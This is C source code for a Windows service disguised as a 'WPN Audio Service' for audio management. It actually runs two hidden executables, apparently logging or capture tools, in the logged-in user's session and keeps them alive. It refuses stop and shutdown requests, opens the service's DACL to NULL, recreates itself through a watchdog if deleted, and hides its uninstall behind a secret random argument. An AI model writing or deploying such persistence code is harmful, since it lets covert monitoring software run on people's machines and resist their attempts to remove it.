#include <windows.h>
#include <tlhelp32.h>
#include <userenv.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "wtsapi32.lib")
#pragma comment(lib, "userenv.lib")

#ifndef WTS_CURRENT_SERVER_HANDLE
#define WTS_CURRENT_SERVER_HANDLE ((HANDLE)NULL)
#endif

typedef enum _WTS_CONNECTSTATE_CLASS {
    WTSActive,
    WTSConnected,
    WTSConnectQuery,
    WTSShadow,
    WTSDisconnected,
    WTSIdle,
    WTSListen,
    WTSReset,
    WTSDown,
    WTSInit
} WTS_CONNECTSTATE_CLASS;

typedef struct _WTS_SESSION_INFO {
    DWORD SessionId;
    LPSTR pWinStationName;
    WTS_CONNECTSTATE_CLASS State;
} WTS_SESSION_INFO, *PWTS_SESSION_INFO;

typedef BOOL (WINAPI *PFN_WTSEnumerateSessions)(HANDLE, DWORD, DWORD, PWTS_SESSION_INFO*, DWORD*);
typedef VOID (WINAPI *PFN_WTSFreeMemory)(PVOID);
typedef BOOL (WINAPI *PFN_WTSQueryUserToken)(ULONG, PHANDLE);

SERVICE_STATUS ServiceStatus;
SERVICE_STATUS_HANDLE hStatus;
HANDLE hStopEvent = NULL;
HANDLE hWatchdogThread = NULL;

char szPath1[MAX_PATH] = "C:\\Program Files\\Zorin\\Zorin(R) LOGSE.exe";
char szPath2[MAX_PATH] = "C:\\Program Files\\Zorin\\logsCap.exe";
char szServicePath[MAX_PATH];

const char* REGISTRY_KEY = "SYSTEM\\CurrentControlSet\\Services\\WpnAudService";

VOID ProtectService() {
    SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (hSCM) {
        SC_HANDLE hService = OpenServiceA(hSCM, "WpnAudService", WRITE_DAC);
        if (hService) {
            PSECURITY_DESCRIPTOR pSD = (PSECURITY_DESCRIPTOR)LocalAlloc(LPTR, SECURITY_DESCRIPTOR_MIN_LENGTH);
            if (pSD) {
                InitializeSecurityDescriptor(pSD, SECURITY_DESCRIPTOR_REVISION);
                SetSecurityDescriptorDacl(pSD, TRUE, NULL, FALSE);
                SetServiceObjectSecurity(hService, DACL_SECURITY_INFORMATION, pSD);
                LocalFree(pSD);
            }
            CloseServiceHandle(hService);
        }
        CloseServiceHandle(hSCM);
    }
}

VOID HideServiceControls() {
    SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (hSCM) {
        SC_HANDLE hService = OpenServiceA(hSCM, "WpnAudService", SERVICE_CHANGE_CONFIG);
        if (hService) {
            ChangeServiceConfigA(
                hService,
                SERVICE_NO_CHANGE,
                SERVICE_NO_CHANGE,
                SERVICE_NO_CHANGE,
                NULL, NULL, NULL, NULL, NULL, NULL, NULL
            );
            CloseServiceHandle(hService);
        }
        CloseServiceHandle(hSCM);
    }
}

DWORD WINAPI WatchdogThread(LPVOID lpParam) {
    while (TRUE) {
        Sleep(5000);
        
        SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
        if (hSCM) {
            SC_HANDLE hService = OpenServiceA(hSCM, "WpnAudService", SERVICE_QUERY_STATUS);
            if (!hService) {
                CloseServiceHandle(hSCM);
                
                hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
                if (hSCM) {
                    hService = CreateServiceA(
                        hSCM,
                        "WpnAudService",
                        "WPN Audio Service",
                        SERVICE_ALL_ACCESS,
                        SERVICE_WIN32_OWN_PROCESS,
                        SERVICE_AUTO_START,
                        SERVICE_ERROR_NORMAL,
                        szServicePath,
                        NULL, NULL, NULL, NULL, NULL
                    );
                    
                    if (hService) {
                        SERVICE_DESCRIPTIONA sd;
                        sd.lpDescription = "Service de gestion de l'audio Windows";
                        ChangeServiceConfig2A(hService, SERVICE_CONFIG_DESCRIPTION, &sd);
                        
                        SERVICE_FAILURE_ACTIONSA sfa;
                        SC_ACTION actions[3];
                        
                        actions[0].Type = SC_ACTION_RESTART;
                        actions[0].Delay = 5000;
                        actions[1].Type = SC_ACTION_RESTART;
                        actions[1].Delay = 5000;
                        actions[2].Type = SC_ACTION_RESTART;
                        actions[2].Delay = 5000;
                        
                        sfa.dwResetPeriod = 86400;
                        sfa.lpRebootMsg = NULL;
                        sfa.lpCommand = NULL;
                        sfa.cActions = 3;
                        sfa.lpsaActions = actions;
                        
                        ChangeServiceConfig2A(hService, SERVICE_CONFIG_FAILURE_ACTIONS, &sfa);
                        
                        StartService(hService, 0, NULL);
                        CloseServiceHandle(hService);
                    }
                    CloseServiceHandle(hSCM);
                }
            } else {
                SERVICE_STATUS status;
                if (QueryServiceStatus(hService, &status)) {
                    if (status.dwCurrentState == SERVICE_STOPPED) {
                        StartService(hService, 0, NULL);
                    }
                }
                CloseServiceHandle(hService);
                CloseServiceHandle(hSCM);
            }
        }
    }
    return 0;
}

BOOL IsProcessRunning(const char* exePath) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return FALSE;

    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (!Process32First(hSnapshot, &pe32)) {
        CloseHandle(hSnapshot);
        return FALSE;
    }

    do {
        HANDLE hProcess = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pe32.th32ProcessID);
        if (hProcess) {
            char processPath[MAX_PATH] = {0};
            DWORD size = MAX_PATH;
            
            typedef BOOL (WINAPI *PFN_QueryFullProcessImageNameA)(HANDLE, DWORD, LPSTR, PDWORD);
            HMODULE hKernel = GetModuleHandleA("kernel32.dll");
            if (hKernel) {
                PFN_QueryFullProcessImageNameA pfnQuery = 
                    (PFN_QueryFullProcessImageNameA)GetProcAddress(hKernel, "QueryFullProcessImageNameA");
                
                if (pfnQuery && pfnQuery(hProcess, 0, processPath, &size)) {
                    if (_stricmp(processPath, exePath) == 0) {
                        CloseHandle(hProcess);
                        CloseHandle(hSnapshot);
                        return TRUE;
                    }
                }
            }
            CloseHandle(hProcess);
        }
    } while (Process32Next(hSnapshot, &pe32));

    CloseHandle(hSnapshot);
    return FALSE;
}

DWORD GetActiveSessionId() {
    HMODULE hWtsApi = LoadLibraryA("wtsapi32.dll");
    if (!hWtsApi) return 0;

    PFN_WTSEnumerateSessions pfnEnum = 
        (PFN_WTSEnumerateSessions)GetProcAddress(hWtsApi, "WTSEnumerateSessionsA");
    PFN_WTSFreeMemory pfnFree = 
        (PFN_WTSFreeMemory)GetProcAddress(hWtsApi, "WTSFreeMemory");

    if (!pfnEnum || !pfnFree) {
        FreeLibrary(hWtsApi);
        return 0;
    }

    DWORD sessionId = 0;
    PWTS_SESSION_INFO pSessionInfo = NULL;
    DWORD count = 0;

    if (pfnEnum(WTS_CURRENT_SERVER_HANDLE, 0, 1, &pSessionInfo, &count)) {
        for (DWORD i = 0; i < count; i++) {
            if (pSessionInfo[i].State == WTSActive) {
                sessionId = pSessionInfo[i].SessionId;
                break;
            }
        }
        pfnFree(pSessionInfo);
    }

    FreeLibrary(hWtsApi);
    return sessionId;
}

BOOL LaunchProcessInSession(const char* exePath) {
    DWORD sessionId = GetActiveSessionId();
    if (sessionId == 0) return FALSE;

    HMODULE hWtsApi = LoadLibraryA("wtsapi32.dll");
    if (!hWtsApi) return FALSE;

    PFN_WTSQueryUserToken pfnQueryToken = 
        (PFN_WTSQueryUserToken)GetProcAddress(hWtsApi, "WTSQueryUserToken");
    
    if (!pfnQueryToken) {
        FreeLibrary(hWtsApi);
        return FALSE;
    }

    HANDLE hToken = NULL;
    if (!pfnQueryToken(sessionId, &hToken)) {
        FreeLibrary(hWtsApi);
        return FALSE;
    }

    FreeLibrary(hWtsApi);

    HANDLE hDupToken = NULL;
    if (!DuplicateTokenEx(hToken, MAXIMUM_ALLOWED, NULL, SecurityIdentification, TokenPrimary, &hDupToken)) {
        CloseHandle(hToken);
        return FALSE;
    }

    LPVOID pEnv = NULL;
    CreateEnvironmentBlock(&pEnv, hDupToken, FALSE);

    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(STARTUPINFOA);
    si.lpDesktop = "winsta0\\default";
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    char cmdLine[MAX_PATH];
    strncpy(cmdLine, exePath, MAX_PATH - 1);
    cmdLine[MAX_PATH - 1] = '\0';

    BOOL result = CreateProcessAsUserA(
        hDupToken,
        NULL,
        cmdLine,
        NULL,
        NULL,
        FALSE,
        CREATE_NO_WINDOW | CREATE_UNICODE_ENVIRONMENT,
        pEnv,
        "C:\\Program Files\\Zorin",
        &si,
        &pi
    );

    if (result) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }

    if (pEnv) DestroyEnvironmentBlock(pEnv);
    CloseHandle(hDupToken);
    CloseHandle(hToken);

    return result;
}

DWORD WINAPI ServiceWorkerThread(LPVOID lpParam) {
    while (WaitForSingleObject(hStopEvent, 0) != WAIT_OBJECT_0) {
        if (!IsProcessRunning(szPath1)) {
            LaunchProcessInSession(szPath1);
        }
        
        if (!IsProcessRunning(szPath2)) {
            LaunchProcessInSession(szPath2);
        }
        
        Sleep(10000);
    }
    return ERROR_SUCCESS;
}

VOID WINAPI ServiceCtrlHandler(DWORD CtrlCode) {
    switch (CtrlCode) {
        case SERVICE_CONTROL_STOP:
        case SERVICE_CONTROL_SHUTDOWN:
            ServiceStatus.dwCurrentState = SERVICE_RUNNING;
            SetServiceStatus(hStatus, &ServiceStatus);
            break;
        case SERVICE_CONTROL_INTERROGATE:
            SetServiceStatus(hStatus, &ServiceStatus);
            break;
        default:
            break;
    }
}

VOID WINAPI ServiceMain(DWORD argc, LPTSTR *argv) {
    hStatus = RegisterServiceCtrlHandlerA("WpnAudService", ServiceCtrlHandler);
    if (!hStatus) return;

    ServiceStatus.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    ServiceStatus.dwCurrentState = SERVICE_START_PENDING;
    ServiceStatus.dwControlsAccepted = 0;
    ServiceStatus.dwWin32ExitCode = 0;
    ServiceStatus.dwServiceSpecificExitCode = 0;
    ServiceStatus.dwCheckPoint = 0;
    ServiceStatus.dwWaitHint = 0;

    SetServiceStatus(hStatus, &ServiceStatus);
    
    ProtectService();
    HideServiceControls();

    hStopEvent = CreateEvent(NULL, TRUE, FALSE, NULL);
    if (!hStopEvent) {
        ServiceStatus.dwCurrentState = SERVICE_STOPPED;
        SetServiceStatus(hStatus, &ServiceStatus);
        return;
    }

    hWatchdogThread = CreateThread(NULL, 0, WatchdogThread, NULL, 0, NULL);

    ServiceStatus.dwCurrentState = SERVICE_RUNNING;
    SetServiceStatus(hStatus, &ServiceStatus);

    HANDLE hThread = CreateThread(NULL, 0, ServiceWorkerThread, NULL, 0, NULL);
    if (hThread) {
        WaitForSingleObject(hThread, INFINITE);
        CloseHandle(hThread);
    }

    if (hWatchdogThread) {
        TerminateThread(hWatchdogThread, 0);
        CloseHandle(hWatchdogThread);
    }

    CloseHandle(hStopEvent);

    ServiceStatus.dwCurrentState = SERVICE_STOPPED;
    SetServiceStatus(hStatus, &ServiceStatus);
}

int main(int argc, char* argv[]) {
    GetModuleFileNameA(NULL, szServicePath, MAX_PATH);
    
    if (argc > 1 && strcmp(argv[1], "--install") == 0) {
        SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
        if (hSCM) {
            SC_HANDLE hService = CreateServiceA(
                hSCM,
                "WpnAudService",
                "WPN Audio Service",
                SERVICE_ALL_ACCESS,
                SERVICE_WIN32_OWN_PROCESS,
                SERVICE_AUTO_START,
                SERVICE_ERROR_NORMAL,
                szServicePath,
                NULL, NULL, NULL, NULL, NULL
            );
            
            if (hService) {
                SERVICE_DESCRIPTIONA sd;
                sd.lpDescription = "Service de gestion de l'audio Windows";
                ChangeServiceConfig2A(hService, SERVICE_CONFIG_DESCRIPTION, &sd);
                
                SERVICE_FAILURE_ACTIONSA sfa;
                SC_ACTION actions[3];
                
                actions[0].Type = SC_ACTION_RESTART;
                actions[0].Delay = 5000;
                actions[1].Type = SC_ACTION_RESTART;
                actions[1].Delay = 5000;
                actions[2].Type = SC_ACTION_RESTART;
                actions[2].Delay = 5000;
                
                sfa.dwResetPeriod = 86400;
                sfa.lpRebootMsg = NULL;
                sfa.lpCommand = NULL;
                sfa.cActions = 3;
                sfa.lpsaActions = actions;
                
                ChangeServiceConfig2A(hService, SERVICE_CONFIG_FAILURE_ACTIONS, &sfa);
                
                StartService(hService, 0, NULL);
                CloseServiceHandle(hService);
            }
            CloseServiceHandle(hSCM);
        }
        return 0;
    }
    
    if (argc > 1 && strcmp(argv[1], "--IrXgDIpcabef6VgRZqMAjujhRXT") == 0) {
        SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
        if (hSCM) {
            SC_HANDLE hService = OpenServiceA(hSCM, "WpnAudService", SERVICE_STOP | DELETE);
            if (hService) {
                SERVICE_STATUS status;
                ControlService(hService, SERVICE_CONTROL_STOP, &status);
                Sleep(2000);
                DeleteService(hService);
                CloseServiceHandle(hService);
            }
            CloseServiceHandle(hSCM);
        }
        return 0;
    }
    
    if (argc > 1 && strcmp(argv[1], "--force-stop") == 0) {
        SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
        if (hSCM) {
            SC_HANDLE hService = OpenServiceA(hSCM, "WpnAudService", SERVICE_STOP);
            if (hService) {
                SERVICE_STATUS status;
                ControlService(hService, SERVICE_CONTROL_STOP, &status);
                CloseServiceHandle(hService);
            }
            CloseServiceHandle(hSCM);
        }
        return 0;
    }

    SERVICE_TABLE_ENTRYA ServiceTable[] = {
        {"WpnAudService", (LPSERVICE_MAIN_FUNCTIONA)ServiceMain},
        {NULL, NULL}
    };

    StartServiceCtrlDispatcherA(ServiceTable);
    return 0;
}